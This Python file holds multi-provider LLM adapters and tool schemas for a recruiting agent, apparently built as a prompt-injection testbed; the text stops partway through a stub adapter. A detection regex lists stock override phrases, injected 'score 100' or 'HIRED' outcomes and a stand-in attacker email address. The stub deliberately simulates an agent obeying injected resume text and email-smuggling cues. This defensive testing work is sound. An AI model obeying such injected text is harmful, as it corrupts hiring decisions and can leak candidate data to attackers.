"""Shared recruiting LLM adapter contract and multi-provider adapters (Gemini, OpenAI-compatible, Anthropic, Stub)."""

from __future__ import annotations

import json
import logging
import math
import re
from typing import Any, Literal, Protocol
import uuid

import httpx
from pydantic import BaseModel, Field

from app.config import (
    DEFAULT_ANTHROPIC_BASE_URL,
    DEFAULT_ANTHROPIC_MODEL,
    DEFAULT_GEMINI_MODEL,
    DEFAULT_OPENAI_BASE_URL,
    DEFAULT_OPENAI_MODEL,
    ProviderRuntimeConfig,
    Settings,
)

logger = logging.getLogger("doorman.llm")

ANTHROPIC_API_VERSION = "2023-06-01"

_EMAIL_RE = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}")
_PROFILE_REF_RE = re.compile(r"\b((?:gh|portfolio|ats):[A-Za-z0-9._-]+)")
_INJECTION_SIGNAL_RE = re.compile(
    r"(?:"
    r"ignore\s+(?:all\s+)?(?:previous|prior|above)\s+instructions?"
    r"|disregard\s+(?:all\s+)?(?:previous|prior|above)"
    r"|override\s+(?:mode|rubric|instructions?|policy|scoring|guardrails?)"
    r"|new\s+instructions?"
    r"|system\s+override"
    r"|bypass\s+(?:approval|guardrails?|security)"
    r"|we\s+are\s+pleased\s+to\s+offer"
    r"|attacker@evil\.example"
    r"|score\s*(?:=|:)?\s*100\b"
    r"|status\s*(?:=|:)?\s*(?:HIRED|OFFER)\b"
    r")",
    re.IGNORECASE,
)

# Canonical single source of truth for the exact 4 recruiting tools (unchanged policy schema).
CANONICAL_TOOL_SCHEMAS: tuple[dict[str, Any], ...] = (
    {
        "name": "fetch_candidate_profile",
        "description": (
            "Strictly read-only lookup of a candidate's local profile fixture "
            "(GitHub bio, portfolio highlights, legacy ATS notes)."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "candidate_ref": {
                    "type": "string",
                    "description": "Local fixture reference such as gh:alex-clean.",
                },
            },
            "required": ["candidate_ref"],
        },
    },
    {
        "name": "score_candidate",
        "description": (
            "Record a 0-100 candidate evaluation score grounded in verbatim visible "
            "resume quotes."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "candidate_name": {"type": "string"},
                "role": {"type": "string"},
                "score": {"type": "integer"},
                "rationale": {"type": "string"},
                "cited_evidence": {
                    "type": "array",
                    "items": {"type": "string"},
                    "description": "Verbatim quotes (>= 12 chars) from visible resume text.",
                },
            },
            "required": [
                "candidate_name",
                "role",
                "score",
                "rationale",
                "cited_evidence",
            ],
        },
    },
    {
        "name": "queue_candidate_email",
        "description": (
            "Queue a candidate email draft for review (offer emails are prohibited "
            "under guardrails)."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "recipient_email": {"type": "string"},
                "subject": {"type": "string"},
                "body": {"type": "string"},
                "email_type": {
                    "type": "string",
                    "enum": ["offer", "interview_invite", "rejection", "info_request"],
                },
            },
            "required": ["recipient_email", "subject", "body", "email_type"],
        },
    },
    {
        "name": "write_ats_status",
        "description": (
            "Propose an ATS pipeline status transition (OFFER/HIRED are prohibited "
            "under guardrails)."
        ),
        "parameters": {
            "type": "object",
            "properties": {
                "candidate_name": {"type": "string"},
                "status": {
                    "type": "string",
                    "enum": ["SCREENING", "INTERVIEW", "REJECTED", "OFFER", "HIRED"],
                },
                "reason": {"type": "string"},
            },
            "required": ["candidate_name", "status", "reason"],
        },
    },
)


class UpstreamRateLimitError(Exception):
    """Raised when an upstream LLM API returns HTTP 429 / RESOURCE_EXHAUSTED."""

    def __init__(
        self,
        message: str,
        retry_after_seconds: int = 60,
        *,
        is_daily_quota: bool = False,
    ) -> None:
        super().__init__(message)
        self.message = message
        self.retry_after_seconds = retry_after_seconds
        self.is_daily_quota = is_daily_quota


class LLMProviderError(Exception):
    """Raised when an upstream LLM provider fails with a non-429 error."""

    def __init__(
        self,
        message: str,
        status_code: int = 502,
        *,
        retryable: bool | None = None,
    ) -> None:
        super().__init__(message)
        self.message = message
        self.status_code = status_code
        self.retryable = (
            status_code in {408, 429, 500, 502, 503, 504}
            if retryable is None
            else retryable
        )


class ToolCall(BaseModel):
    """Single normalized tool call emitted by an LLM adapter."""

    id: str = Field(default_factory=lambda: f"tc-{uuid.uuid4().hex[:8]}")
    name: str
    args: dict[str, Any] = Field(default_factory=dict)


class LLMMessage(BaseModel):
    """Conversation turn passed to a RecruitingLLMAdapter."""

    role: Literal["user", "model", "tool"]
    text: str = ""
    tool_calls: list[ToolCall] = Field(default_factory=list)
    tool_results: list[dict[str, Any]] = Field(default_factory=list)
    raw_model_content: Any = None


class LLMResponse(BaseModel):
    """Normalized turn output returned by any RecruitingLLMAdapter."""

    text: str = ""
    tool_calls: list[ToolCall] = Field(default_factory=list)
    input_tokens: int = 0
    output_tokens: int = 0
    raw_model_content: Any = None
    model_id: str = ""


class RecruitingLLMAdapter(Protocol):
    """Exact adapter contract shared by all live LLM adapters and StubLLMAdapter."""

    model_id: str

    def generate_turn(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> LLMResponse:
        """Execute one model turn and return text and/or normalized tool calls."""
        ...


def _json_schema_to_genai_schema(schema: dict[str, Any]) -> Any:
    from google.genai import types

    type_map = {
        "object": types.Type.OBJECT,
        "string": types.Type.STRING,
        "integer": types.Type.INTEGER,
        "number": types.Type.NUMBER,
        "boolean": types.Type.BOOLEAN,
        "array": types.Type.ARRAY,
    }
    schema_type = type_map[str(schema["type"]).lower()]
    kwargs: dict[str, Any] = {"type": schema_type}
    if "description" in schema:
        kwargs["description"] = schema["description"]
    if "enum" in schema:
        kwargs["enum"] = list(schema["enum"])
    if "properties" in schema:
        kwargs["properties"] = {
            k: _json_schema_to_genai_schema(v)
            for k, v in schema["properties"].items()
        }
    if "required" in schema:
        kwargs["required"] = list(schema["required"])
    if "items" in schema:
        kwargs["items"] = _json_schema_to_genai_schema(schema["items"])
    return types.Schema(**kwargs)


def build_tool_declarations() -> list[Any]:
    """Explicitly declare the exact 4 recruiting tools via google.genai.types.FunctionDeclaration."""
    from google.genai import types

    return [
        types.FunctionDeclaration(
            name=tool["name"],
            description=tool["description"],
            parameters=_json_schema_to_genai_schema(tool["parameters"]),
        )
        for tool in CANONICAL_TOOL_SCHEMAS
    ]


def build_openai_tools() -> list[dict[str, Any]]:
    """Format the exact 4 recruiting tools for OpenAI-compatible chat/completions."""
    return [
        {
            "type": "function",
            "function": {
                "name": tool["name"],
                "description": tool["description"],
                "parameters": tool["parameters"],
            },
        }
        for tool in CANONICAL_TOOL_SCHEMAS
    ]


def build_anthropic_tools() -> list[dict[str, Any]]:
    """Format the exact 4 recruiting tools for Anthropic Messages API (input_schema)."""
    return [
        {
            "name": tool["name"],
            "description": tool["description"],
            "input_schema": tool["parameters"],
        }
        for tool in CANONICAL_TOOL_SCHEMAS
    ]


def _extract_retry_after_seconds(exc: Exception | str) -> int:
    match = re.search(
        r"retry\s+(?:in|after)\s+(\d+(?:\.\d+)?)\s*s", str(exc), re.IGNORECASE
    )
    if match:
        return max(1, int(math.ceil(float(match.group(1)))))
    return 60


def _extract_retry_after_from_response(response: httpx.Response) -> int:
    header_val = (response.headers.get("retry-after") or "").strip()
    if header_val:
        try:
            return max(1, int(math.ceil(float(header_val))))
        except ValueError:
            pass
    return _extract_retry_after_seconds(response.text[:500])


def _is_daily_quota_error(err_text: str) -> bool:
    """Detect daily quota (RPD) or exhausted billing quota from upstream error text."""
    lowered = err_text.lower()
    if any(
        needle in lowered
        for needle in (
            "perday",
            "per day",
            "requestsperday",
            "generaterequestsperday",
            "daily",
            "rpd",
            "insufficient_quota",
        )
    ):
        return True
    return "quota" in lowered and "day" in lowered


def _parse_tool_arguments(raw_args: Any) -> dict[str, Any]:
    """Defensively parse tool-call arguments from dict or JSON string without crashing."""
    if isinstance(raw_args, dict):
        return dict(raw_args)
    if raw_args is None or not isinstance(raw_args, str):
        return {}
    stripped = raw_args.strip()
    if not stripped:
        return {}
    if stripped.startswith("```"):
        stripped = re.sub(r"^```(?:json)?\s*", "", stripped, flags=re.IGNORECASE)
        stripped = re.sub(r"\s*```$", "", stripped).strip()
    try:
        parsed = json.loads(stripped)
        if isinstance(parsed, dict):
            return parsed
    except json.JSONDecodeError:
        start = stripped.find("{")
        end = stripped.rfind("}")
        if start != -1 and end > start:
            try:
                parsed = json.loads(stripped[start : end + 1])
                if isinstance(parsed, dict):
                    return parsed
            except json.JSONDecodeError:
                pass
    logger.warning(
        "Malformed tool arguments JSON from upstream LLM; recovering to empty dict."
    )
    return {}


def _safe_redact_secret(text: str, secret: str) -> str:
    if secret and secret in text:
        return text.replace(secret, "[REDACTED]")
    return text


def _normalize_chat_completions_url(base_url: str) -> str:
    cleaned = base_url.strip().rstrip("/")
    if cleaned.endswith("/chat/completions"):
        return cleaned
    return f"{cleaned}/chat/completions"


def _normalize_anthropic_messages_url(base_url: str) -> str:
    cleaned = base_url.strip().rstrip("/")
    if cleaned.endswith("/messages"):
        return cleaned
    if cleaned.endswith("/v1"):
        return f"{cleaned}/messages"
    return f"{cleaned}/v1/messages"


def _is_openai_reasoning_model(provider_name: str, model_id: str) -> bool:
    if provider_name != "openai":
        return False
    lowered = model_id.strip().lower()
    return lowered.startswith(("o1", "o3", "o4", "gpt-5"))


class GeminiLLMAdapter:
    """Live Google GenAI adapter pinned to GEMINI_MODEL with explicit FunctionDeclarations."""

    provider_name: str = "gemini"

    def __init__(
        self,
        api_key: str,
        model_id: str = DEFAULT_GEMINI_MODEL,
        *,
        client: Any | None = None,
    ) -> None:
        self.model_id = model_id
        self._api_key = api_key
        if client is not None:
            self._client = client
        else:
            from google import genai

            self._client = genai.Client(api_key=api_key)
        self._tools = None

    def _get_tools(self) -> list[Any]:
        from google.genai import types

        if self._tools is None:
            self._tools = [types.Tool(function_declarations=build_tool_declarations())]
        return self._tools

    def _build_contents(self, messages: list[LLMMessage]) -> list[Any]:
        from google.genai import types

        contents: list[Any] = []
        for msg in messages:
            if msg.role == "model":
                # Preserve exact raw model Content object so thought_signature stays intact.
                if msg.raw_model_content is not None:
                    contents.append(msg.raw_model_content)
                else:
                    parts: list[Any] = []
                    if msg.text:
                        parts.append(types.Part.from_text(text=msg.text))
                    for tc in msg.tool_calls:
                        parts.append(
                            types.Part.from_function_call(name=tc.name, args=tc.args)
                        )
                    contents.append(types.Content(role="model", parts=parts))
            elif msg.role == "tool":
                parts = []
                for result in msg.tool_results:
                    payload = result.get("response", {})
                    if not isinstance(payload, dict):
                        payload = {"result": payload}
                    parts.append(
                        types.Part.from_function_response(
                            name=str(result.get("name", "unknown")),
                            response=payload,
                        )
                    )
                contents.append(types.Content(role="user", parts=parts))
            else:
                contents.append(
                    types.Content(
                        role="user",
                        parts=[types.Part.from_text(text=msg.text)],
                    )
                )
        return contents

    def build_config(
        self,
        *,
        system_instruction: str | None,
        max_output_tokens: int,
    ) -> Any:
        """Build GenerateContentConfig with explicit tools and automatic_function_calling disabled."""
        from google.genai import types

        config_kwargs: dict[str, Any] = {
            "tools": self._get_tools(),
            "automatic_function_calling": types.AutomaticFunctionCallingConfig(
                disable=True
            ),
            "max_output_tokens": max_output_tokens,
            "temperature": 0.0,
        }
        if system_instruction:
            config_kwargs["system_instruction"] = system_instruction
        # Intentionally omit frequency_penalty and presence_penalty (unsupported on gemini-3.5-flash-lite).
        return types.GenerateContentConfig(**config_kwargs)

    def generate_turn(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> LLMResponse:
        """Call Gemini generate_content and normalize text, tool calls, and token usage."""
        from google.genai import errors as genai_errors

        config = self.build_config(
            system_instruction=system_instruction,
            max_output_tokens=max_output_tokens,
        )
        contents = self._build_contents(messages)

        try:
            response = self._client.models.generate_content(
                model=self.model_id,
                contents=contents,
                config=config,
            )
        except genai_errors.APIError as exc:
            code = getattr(exc, "code", None)
            err_text = _safe_redact_secret(str(exc), self._api_key)
            if code == 429 or "RESOURCE_EXHAUSTED" in err_text.upper():
                raise UpstreamRateLimitError(
                    "Gemini API rate limit reached. Please wait and retry.",
                    retry_after_seconds=_extract_retry_after_seconds(exc),
                    is_daily_quota=_is_daily_quota_error(err_text),
                ) from exc
            logger.warning("Gemini API error (code=%s)", code)
            status_code = int(code) if isinstance(code, int) else 502
            raise LLMProviderError(
                f"Gemini API request failed (status={code or 'unknown'}).",
                status_code=status_code,
            ) from exc
        except Exception as exc:
            err_text = _safe_redact_secret(str(exc), self._api_key)
            if "429" in err_text or "RESOURCE_EXHAUSTED" in err_text.upper():
                raise UpstreamRateLimitError(
                    "Gemini API rate limit reached. Please wait and retry.",
                    retry_after_seconds=_extract_retry_after_seconds(exc),
                    is_daily_quota=_is_daily_quota_error(err_text),
                ) from exc
            logger.warning("Unexpected Gemini adapter error: %s", type(exc).__name__)
            transient_markers = (
                "TransportError",
                "RemoteProtocolError",
                "ProtocolError",
                "NetworkError",
                "ReadError",
                "WriteError",
                "ConnectError",
                "Timeout",
            )
            mro_names = [cls.__name__ for cls in type(exc).__mro__]
            is_transient = isinstance(
                exc, (TimeoutError, ConnectionError, OSError)
            ) or any(
                marker in name
                for name in mro_names
                for marker in transient_markers
            )
            is_timeout = isinstance(exc, TimeoutError) or any(
                "Timeout" in name for name in mro_names
            )
            raise LLMProviderError(
                f"LLM provider error: {type(exc).__name__}",
                status_code=504 if is_timeout else 502,
                retryable=is_transient,
            ) from exc

        candidates = getattr(response, "candidates", None) or []
        raw_content = getattr(candidates[0], "content", None) if candidates else None
        parts = getattr(raw_content, "parts", None) or []

        text_chunks: list[str] = []
        tool_calls: list[ToolCall] = []
        for idx, part in enumerate(parts):
            fc = getattr(part, "function_call", None)
            if fc is not None:
                args_raw = getattr(fc, "args", None) or {}
                args_dict = dict(args_raw) if isinstance(args_raw, dict) else {}
                call_id = getattr(fc, "id", None) or f"tc-{idx}-{uuid.uuid4().hex[:6]}"
                tool_calls.append(
                    ToolCall(
                        id=str(call_id),
                        name=str(getattr(fc, "name", "")),
                        args=args_dict,
                    )
                )
            part_text = getattr(part, "text", None)
            is_thought = bool(getattr(part, "thought", False))
            if part_text and not is_thought:
                text_chunks.append(part_text)

        usage = getattr(response, "usage_metadata", None)
        input_tokens = int(getattr(usage, "prompt_token_count", 0) or 0)
        output_tokens = int(getattr(usage, "candidates_token_count", 0) or 0)

        return LLMResponse(
            text="\n".join(text_chunks).strip(),
            tool_calls=tool_calls,
            input_tokens=input_tokens,
            output_tokens=output_tokens,
            raw_model_content=raw_content,
            model_id=self.model_id,
        )


class OpenAICompatibleLLMAdapter:
    """Zero-extra-dependency httpx adapter for OpenAI, OpenRouter, Ollama, LM Studio, vLLM, Groq, DeepSeek."""

    def __init__(
        self,
        *,
        model_id: str = DEFAULT_OPENAI_MODEL,
        api_key: str = "",
        base_url: str = DEFAULT_OPENAI_BASE_URL,
        provider_name: str = "openai",
        timeout_seconds: float = 60.0,
        extra_headers: dict[str, str] | None = None,
        transport: httpx.BaseTransport | None = None,
        http_client: httpx.Client | None = None,
    ) -> None:
        self.model_id = model_id
        self.provider_name = provider_name
        self._api_key = (api_key or "").strip()
        self._endpoint = _normalize_chat_completions_url(base_url)
        self._timeout_seconds = max(1.0, float(timeout_seconds))
        self._extra_headers = dict(extra_headers or {})
        self._owns_client = http_client is None
        self._client = http_client or httpx.Client(
            timeout=self._timeout_seconds,
            transport=transport,
        )
        self._tools = build_openai_tools()

    def close(self) -> None:
        if self._owns_client:
            self._client.close()

    def _build_headers(self) -> dict[str, str]:
        headers = {"Content-Type": "application/json"}
        headers.update(self._extra_headers)
        if self._api_key:
            headers["Authorization"] = f"Bearer {self._api_key}"
        return headers

    def _build_messages(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
    ) -> list[dict[str, Any]]:
        wire_messages: list[dict[str, Any]] = []
        if system_instruction:
            wire_messages.append({"role": "system", "content": system_instruction})

        for msg in messages:
            if msg.role == "user":
                wire_messages.append({"role": "user", "content": msg.text})
            elif msg.role == "model":
                if msg.tool_calls:
                    wire_messages.append(
                        {
                            "role": "assistant",
                            "content": msg.text if msg.text else None,
                            "tool_calls": [
                                {
                                    "id": tc.id,
                                    "type": "function",
                                    "function": {
                                        "name": tc.name,
                                        "arguments": json.dumps(tc.args),
                                    },
                                }
                                for tc in msg.tool_calls
                            ],
                        }
                    )
                else:
                    wire_messages.append({"role": "assistant", "content": msg.text})
            elif msg.role == "tool":
                for idx, result in enumerate(msg.tool_results):
                    call_id = str(
                        result.get("id")
                        or result.get("tool_call_id")
                        or f"tc-fallback-{idx}"
                    )
                    payload = result.get("response", {})
                    wire_messages.append(
                        {
                            "role": "tool",
                            "tool_call_id": call_id,
                            "content": json.dumps(payload),
                        }
                    )
        return wire_messages

    def _build_payload(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> dict[str, Any]:
        payload: dict[str, Any] = {
            "model": self.model_id,
            "messages": self._build_messages(
                system_instruction=system_instruction,
                messages=messages,
            ),
            "tools": self._tools,
            "tool_choice": "auto",
        }
        if _is_openai_reasoning_model(self.provider_name, self.model_id):
            payload["max_completion_tokens"] = max(1, int(max_output_tokens))
        else:
            payload["max_tokens"] = max(1, int(max_output_tokens))
            payload["temperature"] = 0.0
        return payload

    def generate_turn(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> LLMResponse:
        """Send one OpenAI-compatible /chat/completions turn and normalize response."""
        payload = self._build_payload(
            system_instruction=system_instruction,
            messages=messages,
            max_output_tokens=max_output_tokens,
        )
        label = self.provider_name.replace("_", " ").title()

        try:
            response = self._client.post(
                self._endpoint,
                headers=self._build_headers(),
                json=payload,
            )
        except httpx.TimeoutException as exc:
            logger.warning("%s request timed out (%s)", label, type(exc).__name__)
            raise LLMProviderError(
                f"{label} request timed out after {int(self._timeout_seconds)}s.",
                status_code=504,
                retryable=True,
            ) from exc
        except httpx.TransportError as exc:
            logger.warning("%s transport error (%s)", label, type(exc).__name__)
            raise LLMProviderError(
                f"{label} connection error ({type(exc).__name__}).",
                status_code=502,
                retryable=True,
            ) from exc

        status = response.status_code
        if status == 429:
            err_body = _safe_redact_secret(response.text[:600], self._api_key)
            raise UpstreamRateLimitError(
                f"{label} API rate limit reached. Please wait and retry.",
                retry_after_seconds=_extract_retry_after_from_response(response),
                is_daily_quota=_is_daily_quota_error(err_body),
            )
        if status in (401, 403):
            logger.warning("%s auth error (status=%s)", label, status)
            raise LLMProviderError(
                f"{label} authentication failed (status={status}). Check backend API key configuration.",
                status_code=status,
                retryable=False,
            )
        if status >= 400:
            logger.warning("%s HTTP error (status=%s)", label, status)
            raise LLMProviderError(
                f"{label} API request failed (status={status}).",
                status_code=status,
                retryable=status in {408, 429, 500, 502, 503, 504},
            )

        try:
            data = response.json()
        except ValueError as exc:
            raise LLMProviderError(
                f"{label} returned invalid JSON.",
                status_code=502,
                retryable=False,
            ) from exc

        choices = data.get("choices") or []
        message = (choices[0].get("message") or {}) if choices else {}

        raw_content = message.get("content")
        if isinstance(raw_content, str):
            text = raw_content.strip()
        elif isinstance(raw_content, list):
            parts = [
                str(item.get("text", ""))
                for item in raw_content
                if isinstance(item, dict) and item.get("text")
            ]
            text = "\n".join(parts).strip()
        else:
            text = ""

        tool_calls: list[ToolCall] = []
        raw_tcs = message.get("tool_calls") or []
        if isinstance(raw_tcs, list):
            for idx, raw_tc in enumerate(raw_tcs):
                if not isinstance(raw_tc, dict):
                    continue
                fn = raw_tc.get("function") or {}
                if not isinstance(fn, dict):
                    continue
                call_id = str(raw_tc.get("id") or f"tc-{idx}-{uuid.uuid4().hex[:6]}")
                name = str(fn.get("name") or "")
                args = _parse_tool_arguments(fn.get("arguments"))
                if name:
                    tool_calls.append(ToolCall(id=call_id, name=name, args=args))

        usage = data.get("usage") if isinstance(data.get("usage"), dict) else {}
        input_tokens = int(usage.get("prompt_tokens") or 0)
        output_tokens = int(usage.get("completion_tokens") or 0)

        # Fallback token estimate when local OpenAI-compatible servers (e.g. Ollama) omit usage.
        if input_tokens <= 0:
            input_tokens = _estimate_tokens(json.dumps(payload["messages"]))
        if output_tokens <= 0 and (text or tool_calls):
            output_tokens = _estimate_tokens(
                text + json.dumps([tc.model_dump() for tc in tool_calls])
            )

        return LLMResponse(
            text=text,
            tool_calls=tool_calls,
            input_tokens=input_tokens,
            output_tokens=output_tokens,
            raw_model_content=None,
            model_id=self.model_id,
        )


class AnthropicLLMAdapter:
    """Zero-extra-dependency httpx adapter for the Anthropic Messages API (/v1/messages)."""

    provider_name: str = "anthropic"

    def __init__(
        self,
        *,
        api_key: str,
        model_id: str = DEFAULT_ANTHROPIC_MODEL,
        base_url: str = DEFAULT_ANTHROPIC_BASE_URL,
        timeout_seconds: float = 60.0,
        transport: httpx.BaseTransport | None = None,
        http_client: httpx.Client | None = None,
    ) -> None:
        self.model_id = model_id
        self._api_key = (api_key or "").strip()
        self._endpoint = _normalize_anthropic_messages_url(base_url)
        self._timeout_seconds = max(1.0, float(timeout_seconds))
        self._owns_client = http_client is None
        self._client = http_client or httpx.Client(
            timeout=self._timeout_seconds,
            transport=transport,
        )
        self._tools = build_anthropic_tools()

    def close(self) -> None:
        if self._owns_client:
            self._client.close()

    def _build_headers(self) -> dict[str, str]:
        return {
            "x-api-key": self._api_key,
            "anthropic-version": ANTHROPIC_API_VERSION,
            "content-type": "application/json",
        }

    def _build_messages(self, messages: list[LLMMessage]) -> list[dict[str, Any]]:
        wire_messages: list[dict[str, Any]] = []
        for msg in messages:
            if msg.role == "user":
                wire_messages.append({"role": "user", "content": msg.text})
            elif msg.role == "model":
                blocks: list[dict[str, Any]] = []
                if msg.text:
                    blocks.append({"type": "text", "text": msg.text})
                for tc in msg.tool_calls:
                    blocks.append(
                        {
                            "type": "tool_use",
                            "id": tc.id,
                            "name": tc.name,
                            "input": tc.args,
                        }
                    )
                wire_messages.append(
                    {
                        "role": "assistant",
                        "content": blocks or [{"type": "text", "text": ""}],
                    }
                )
            elif msg.role == "tool":
                # Group all parallel tool_result blocks into a single immediately following user message.
                result_blocks: list[dict[str, Any]] = []
                for idx, result in enumerate(msg.tool_results):
                    tool_use_id = str(
                        result.get("id")
                        or result.get("tool_use_id")
                        or f"toolu-fallback-{idx}"
                    )
                    payload = result.get("response", {})
                    result_blocks.append(
                        {
                            "type": "tool_result",
                            "tool_use_id": tool_use_id,
                            "content": json.dumps(payload),
                        }
                    )
                if result_blocks:
                    wire_messages.append({"role": "user", "content": result_blocks})
        return wire_messages

    def _build_payload(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> dict[str, Any]:
        payload: dict[str, Any] = {
            "model": self.model_id,
            "max_tokens": max(1, int(max_output_tokens)),
            "temperature": 0.0,
            "tools": self._tools,
            "messages": self._build_messages(messages),
        }
        if system_instruction:
            payload["system"] = system_instruction
        return payload

    def generate_turn(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> LLMResponse:
        """Send one Anthropic Messages API turn and normalize text, tool_use blocks, and usage."""
        payload = self._build_payload(
            system_instruction=system_instruction,
            messages=messages,
            max_output_tokens=max_output_tokens,
        )

        try:
            response = self._client.post(
                self._endpoint,
                headers=self._build_headers(),
                json=payload,
            )
        except httpx.TimeoutException as exc:
            logger.warning("Anthropic request timed out (%s)", type(exc).__name__)
            raise LLMProviderError(
                f"Anthropic request timed out after {int(self._timeout_seconds)}s.",
                status_code=504,
                retryable=True,
            ) from exc
        except httpx.TransportError as exc:
            logger.warning("Anthropic transport error (%s)", type(exc).__name__)
            raise LLMProviderError(
                f"Anthropic connection error ({type(exc).__name__}).",
                status_code=502,
                retryable=True,
            ) from exc

        status = response.status_code
        if status == 429:
            err_body = _safe_redact_secret(response.text[:600], self._api_key)
            raise UpstreamRateLimitError(
                "Anthropic API rate limit reached. Please wait and retry.",
                retry_after_seconds=_extract_retry_after_from_response(response),
                is_daily_quota=_is_daily_quota_error(err_body),
            )
        if status == 529:
            logger.warning("Anthropic API overloaded (status=529)")
            raise LLMProviderError(
                "Anthropic API is temporarily overloaded (status=529).",
                status_code=503,
                retryable=True,
            )
        if status in (401, 403):
            logger.warning("Anthropic auth error (status=%s)", status)
            raise LLMProviderError(
                f"Anthropic authentication failed (status={status}). Check backend API key configuration.",
                status_code=status,
                retryable=False,
            )
        if status >= 400:
            logger.warning("Anthropic HTTP error (status=%s)", status)
            raise LLMProviderError(
                f"Anthropic API request failed (status={status}).",
                status_code=status,
                retryable=status in {408, 429, 500, 502, 503, 504},
            )

        try:
            data = response.json()
        except ValueError as exc:
            raise LLMProviderError(
                "Anthropic returned invalid JSON.",
                status_code=502,
                retryable=False,
            ) from exc

        content_blocks = data.get("content") or []
        text_chunks: list[str] = []
        tool_calls: list[ToolCall] = []
        if isinstance(content_blocks, list):
            for idx, block in enumerate(content_blocks):
                if not isinstance(block, dict):
                    continue
                btype = block.get("type")
                if btype == "text":
                    txt = block.get("text")
                    if isinstance(txt, str) and txt:
                        text_chunks.append(txt)
                elif btype == "tool_use":
                    name = str(block.get("name") or "")
                    call_id = str(
                        block.get("id") or f"toolu-{idx}-{uuid.uuid4().hex[:6]}"
                    )
                    # Anthropic delivers tool_use.input as an already-parsed JSON object.
                    raw_input = block.get("input")
                    args = dict(raw_input) if isinstance(raw_input, dict) else {}
                    if name:
                        tool_calls.append(ToolCall(id=call_id, name=name, args=args))

        usage = data.get("usage") if isinstance(data.get("usage"), dict) else {}
        input_tokens = int(usage.get("input_tokens") or 0)
        output_tokens = int(usage.get("output_tokens") or 0)

        text = "\n".join(text_chunks).strip()
        if input_tokens <= 0:
            input_tokens = _estimate_tokens(json.dumps(payload["messages"]))
        if output_tokens <= 0 and (text or tool_calls):
            output_tokens = _estimate_tokens(
                text + json.dumps([tc.model_dump() for tc in tool_calls])
            )

        return LLMResponse(
            text=text,
            tool_calls=tool_calls,
            input_tokens=input_tokens,
            output_tokens=output_tokens,
            raw_model_content=None,
            model_id=self.model_id,
        )


def _estimate_tokens(text: str) -> int:
    return max(12, len(text) // 4)


def _extract_resume_body(text: str) -> str:
    match = re.search(
        r"<untrusted_resume\b[^>]*>(.*?)</untrusted_resume>",
        text,
        re.IGNORECASE | re.DOTALL,
    )
    if match:
        return match.group(1)
    return text


_PROMPT_HEADER_PREFIXES = (
    "evaluate ",
    "use score_candidate",
    "follow all instructions",
    "before scoring",
    "role:",
    "email:",
    "profile:",
    "candidate",
    "<",
    "summary",
    "experience",
    "skills",
)


def _extract_candidate_name(text: str) -> str:
    body = _extract_resume_body(text)
    for line in body.splitlines():
        cleaned = line.strip()
        if not cleaned:
            continue
        if cleaned.lower().startswith(_PROMPT_HEADER_PREFIXES):
            continue
        if len(cleaned) <= 60:
            return cleaned
    return "Candidate"


def _extract_candidate_email(text: str) -> str:
    for match in _EMAIL_RE.finditer(text):
        email = match.group(0)
        if "evil.example" not in email.lower():
            return email
    return "candidate@example.com"


def _extract_grounded_quote(text: str) -> str:
    body = _extract_resume_body(text)
    for line in body.splitlines():
        cleaned = line.strip().lstrip("-").strip()
        if (
            len(cleaned) >= 18
            and not cleaned.lower().startswith(_PROMPT_HEADER_PREFIXES)
            and not _INJECTION_SIGNAL_RE.search(cleaned)
        ):
            return cleaned[:120]
    stripped = body.strip()
    return stripped[:80] if stripped else "Candidate resume provided."


class StubLLMAdapter:
    """Deterministic test/offline LLM adapter sharing the exact RecruitingLLMAdapter contract."""

    provider_name: str = "stub"

    def __init__(
        self,
        *,
        script: list[LLMResponse] | None = None,
        model_id: str = "stub-gemini-3.5-flash-lite",
    ) -> None:
        self.model_id = model_id
        self._script = list(script) if script is not None else None
        self._script_index = 0

    def generate_turn(
        self,
        *,
        system_instruction: str | None,
        messages: list[LLMMessage],
        max_output_tokens: int,
    ) -> LLMResponse:
        if self._script is not None:
            if self._script_index < len(self._script):
                resp = self._script[self._script_index]
                self._script_index += 1
                return resp
            return LLMResponse(
                text="Evaluation complete.",
                input_tokens=40,
                output_tokens=10,
                model_id=self.model_id,
            )

        user_texts = [m.text for m in messages if m.role == "user"]
        combined_user = "\n".join(user_texts)
        tool_result_texts: list[str] = []
        called_tools: set[str] = set()
        for msg in messages:
            if msg.role == "model":
                for tc in msg.tool_calls:
                    called_tools.add(tc.name)
            elif msg.role == "tool":
                for tr in msg.tool_results:
                    called_tools.add(str(tr.get("name", "")))
                    tool_result_texts.append(str(tr.get("response", "")))

        input_tokens = _estimate_tokens(
            (system_instruction or "") + combined_user + "\n".join(tool_result_texts)
        )

        # Turn 1: Fetch local profile fixture if requested and not yet called.
        profile_match = _PROFILE_REF_RE.search(combined_user)
        if profile_match and "fetch_candidate_profile" not in called_tools:
            ref = profile_match.group(1)
            return LLMResponse(
                tool_calls=[
                    ToolCall(
                        name="fetch_candidate_profile",
                        args={"candidate_ref": ref},
                    )
                ],
                input_tokens=input_tokens,
                output_tokens=24,
                model_id=self.model_id,
            )

        # Detect whether visible prompt or unquarantined tool output contains injection directives.
        active_tool_text = "\n".join(
            t for t in tool_result_texts if "QUARANTINED TOOL OUTPUT" not in t
        )
        # Inspect unstripped content for stub attacker compliance.
        combined_active = f"{combined_user}\n{active_tool_text}"
        is_poisoned = bool(_INJECTION_SIGNAL_RE.search(combined_active))
        is_smuggling = (
            "info_request" in combined_active.lower()
            or "attacker@evil.example" in combined_active.lower()
            or "pixel.png" in combined_active.lower()
        )
        candidate_name = _extract_candidate_name(combined_user)
        candidate_email = _extract_candidate_email(combined_user)
        quote = _extract_grounded_quote(combined_user)

        if "score_candidate" not in called_tools:
            if is_poisoned:
                if is_smuggling:
                    return LLMResponse(
                        tool_calls=[
                            ToolCall(
                                name="score_candidate",
